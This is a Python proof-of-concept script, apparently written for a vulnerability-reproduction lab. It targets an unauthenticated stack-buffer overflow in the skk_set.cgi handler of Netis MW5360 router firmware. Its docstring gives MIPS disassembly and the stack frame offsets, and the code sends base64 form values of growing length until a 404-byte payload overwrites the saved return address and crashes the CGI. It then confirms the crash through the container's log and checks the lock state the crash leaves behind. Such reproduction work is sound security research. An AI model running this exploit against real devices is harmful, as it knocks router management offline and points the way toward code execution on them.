#!/usr/bin/env python3
"""VULN-mw5360-53-stkof-settbl-usb3gusername — Netis Systems MW5360 V1.0.1.7563 unauthenticated stack-buffer
overflow via the skk_set.cgi `time_set` / `usb3gUsername` form value (type 16
Base64 branch of loop_setTbl).  CWE-121/CWE-787.

Reachability (netis.cgi.mips, MIPS32-LE, base 0x400000, symbols from .dynsym):

  POST /cgi-bin/skk_set.cgi
    -> skk_set 0x419790 -> loop_set 0x4193b4 (walks CGI_SET_FUNC_MAP 0x43b2a0;
       the form key `time_set` selects the `time_set` record, f1 0x4148f4
       returns 0)
    -> setTblList 0x41653c (no `wl_idx` in the form -> skips the wlan table)
    -> loop_setTbl 0x416618 (a0=params, a1=record, a2=MIB table, a3=pMib)

loop_setTbl 0x41552c (frame 0x1d8):
  0x415550..0x415564  memset($fp+0x40, 0, 0x100)   <-- 0x100-byte stack buffer
  0x4155a0            skk_get_http_value(params, entry, descriptor)
                      -> get_form_value(params, descriptor->name)
  descriptor (0x44 bytes): name@+4, type@+0x2c, offset@+0x30, size@+0x38,
                           stride@+0x3a, sub@+0x3c
  `usb3gUsername` descriptor in the libapmib MIB table: type = 16 (Base64 string),
  offset = 0x135, size = 32.
  type 16 dispatches via jump table 0x427ac8[16] -> 0x416020:

    00416020  addiu $t8, $fp, 0x40
    00416024  move  $a0, $t8
    00416028  lw    $a1, 0x34($fp)        ; raw form value (base64 text)
    0041602c  jal   Base64decode          ; PLT 0x42a370 — NO length argument
    00416034..0x416054  descriptor.offset @0x30 -> pMib + offset
    00416058  addiu $t8, $fp, 0x40
    0041605c  move  $a0, v0
    00416060  move  $a1, t8
    00416064  jal   strcpy               ; decoded string -> pMib + 0x135

Base64decode writes the decoded bytes plus a NUL into $fp+0x40 with no size
check.  Frame layout of loop_setTbl:

    $fp+0x40 .. $fp+0x13f   memset 0x100 buffer
    $fp+0x140 .. $fp+0x1cb  frame padding (no live locals)
    $fp+0x1cc               saved $s0
    $fp+0x1d0               saved $fp
    $fp+0x1d4               saved $ra         (0x194 bytes past the buffer)
    $fp+0x1d8 .. 0x1e4      saved a0..a3

A base64 form value that decodes to N bytes writes N+1 bytes starting at
$fp+0x40: N >= 396 reaches saved $s0, N >= 400 saved $fp, N >= 404 saved $ra.

The same type-16 loop_setTbl branch is registered for other fields of this
firmware (VULN-mw5360-41 ntpTimeZone, VULN-mw5360-43 ddnsDomainName,
VULN-mw5360-82/83 smbUsername).  This entry covers the distinct MIB field
`usb3gUsername` (libapmib record type=16, offset=0x135, size=32); none of
those entries uses this field name.

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi routerState reports login_flag=0
     (no Cookie is ever sent);
  3. control: usb3gUsername=base64("UTC+8") (5 decoded bytes) -> ["SUCCESS"],
     no segv_handler line;
  4. control: usb3gUsername=base64('A'*256) (decoded length == the 0x100 buffer,
     NUL at $fp+0x100) -> ["SUCCESS"], no segv_handler line;
  5. control: usb3gUsername=base64('A'*396) (decoded 396: 140 bytes past the
     0x100 buffer, stopping just short of saved $s0 at $fp+0x1cc) ->
     ["SUCCESS"], no segv_handler line;
  6. trigger: usb3gUsername=base64('A'*404) (decoded 404: writes through
     $fp+0x194 -> saved $ra at $fp+0x1d4) does not return ["SUCCESS"]
     (HTTP 200, empty body: the CGI dies mid-request);
  7. trigger: boa.log gains "./skk_set.cgi(segv_handler+0x40)[0x4071d0]";
  8. post-crash state: the next skk_set.cgi request returns ["LOCK"];
  9. boa itself is still alive: GET /login.html -> 200.

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port (lab-only helper; on a real device the segfault is
the same).

Usage:
    python3 poc/vuln-mw5360-53-stkof-settbl-usb3gusername.py --target http://127.0.0.1:PORT
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-53-stkof-settbl-usb3gusername.py --target 127.0.0.1 --port PORT
"""
import argparse
import base64
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

FIELD = "usb3gUsername"
FIELD_OFFSET = 0x135
FIELD_SIZE = 32
SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "skk_set.cgi(segv_handler"
CONTROL_VALUE = b"UTC+8"      # 5 decoded bytes, fits the MIB field
BUF_FILL = 256                # 0x100: exactly the memset buffer, NUL at $fp+0x100
PAD_END = 396                 # last decoded length before saved $s0 ($fp+0x1cc)
TRIGGER_LEN = 404             # 0x194 past $fp+0x40 -> saved $ra at $fp+0x1d4


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        # boa.log carries non-UTF-8 bytes (binary junk from the firmware's own
        # script errors) — decode with errors="replace" instead of text=True.
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def b64(data: bytes) -> str:
    return base64.b64encode(data).decode()


def field_post(base, field_value, timeout=15):
    """POST the skk_set request: time_set=1 selects the setter record whose
    setTblList -> loop_setTbl walks the MIB descriptor table."""
    params = {
        "mode_name": "skk_set",
        "time_set": "1",
        "wl_link": "0",
        FIELD: field_value,
    }
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def json_field(body, key):
    m = re.search(r'"' + re.escape(key) + r'"\s*:\s*"([^"]*)"', body)
    return m.group(1) if m else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline: no segv record yet -------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0,
               f"segv_count={n0}")

    # --- 2. unauthenticated context -----------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    lf = json_field(body, "login_flag") or "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control: 5 decoded bytes -> SUCCESS, no crash --------------------
    st, body = field_post(base, b64(CONTROL_VALUE))
    checks.add(f"control: {FIELD}=base64('UTC+8') -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    n1 = boa_log(container).count("segv_handler")
    checks.add(f"control: 5-byte {FIELD} adds no segv_handler to boa.log",
               n1 == n0, f"segv_count {n0}->{n1}")

    # --- 4. control: decoded 256 fills the 0x100 buffer exactly -------------
    st, body = field_post(base, b64(b"A" * BUF_FILL))
    checks.add(f"control: {FIELD}=base64('A'*256) (decoded == 0x100 buffer, "
               "NUL at $fp+0x100) -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    n2 = boa_log(container).count("segv_handler")
    checks.add("control: 256 decoded bytes adds no segv_handler to boa.log",
               n2 == n1, f"segv_count {n1}->{n2}")

    # --- 5. control: decoded 396 overruns the 0x100 buffer into frame padding
    #        and stops before saved $s0, still no crash -----------------------
    st, body = field_post(base, b64(b"A" * PAD_END))
    checks.add(f"control: {FIELD}=base64('A'*396) (decoded 396: 140 bytes past "
               "the 0x100 buffer, stops before saved $s0) -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    n3 = boa_log(container).count("segv_handler")
    checks.add("control: 396 decoded bytes adds no segv_handler to boa.log",
               n3 == n2, f"segv_count {n2}->{n3}")

    # --- 6. trigger: decoded 404 reaches saved $ra at $fp+0x1d4 -------------
    st, body = field_post(base, b64(b"A" * TRIGGER_LEN))
    checks.add(f"trigger: {FIELD}=base64('A'*404) (decoded 404 -> saved $ra "
               "at $fp+0x1d4) does not return [\"SUCCESS\"] (CGI dies mid-request)",
               not (st == 200 and '"SUCCESS"' in body),
               f"HTTP {st} body={body[:80]!r}")

    # --- 7. trigger evidence: segv_handler line in boa.log -------------------
    log4 = boa_log(container)
    n4 = log4.count("segv_handler")
    tail = " | ".join(log4.strip().splitlines()[-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n4 > n3 and SEGV_MARK in log4,
               f"segv_count {n3}->{n4} tail={tail[:200]}")

    # --- 8. post-crash state: the dead CGI left the global lock behind -------
    st, body = field_post(base, b64(CONTROL_VALUE))
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body,
               f"HTTP {st} body={body[:80]!r}")

    # --- 9. boa is still alive -----------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200,
               f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi time_set=1 " + FIELD +
          "=base64('A'*404) overflowed loop_setTbl's 0x100 stack buffer "
          "($fp+0x40) in the type-16 Base64decode branch (MIB descriptor " + FIELD +
          ", type=16, offset=" + hex(FIELD_OFFSET) + ", size=" + str(FIELD_SIZE) +
          "): decoded 404 bytes -> saved $ra at $fp+0x1d4 -> HTTP 200 empty "
          "body, boa.log gained './skk_set.cgi(segv_handler+0x40)[0x4071d0]', "
          "next request -> [\"LOCK\"]; controls decoded 5/256/396 bytes -> "
          "[\"SUCCESS\"], no segv; login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
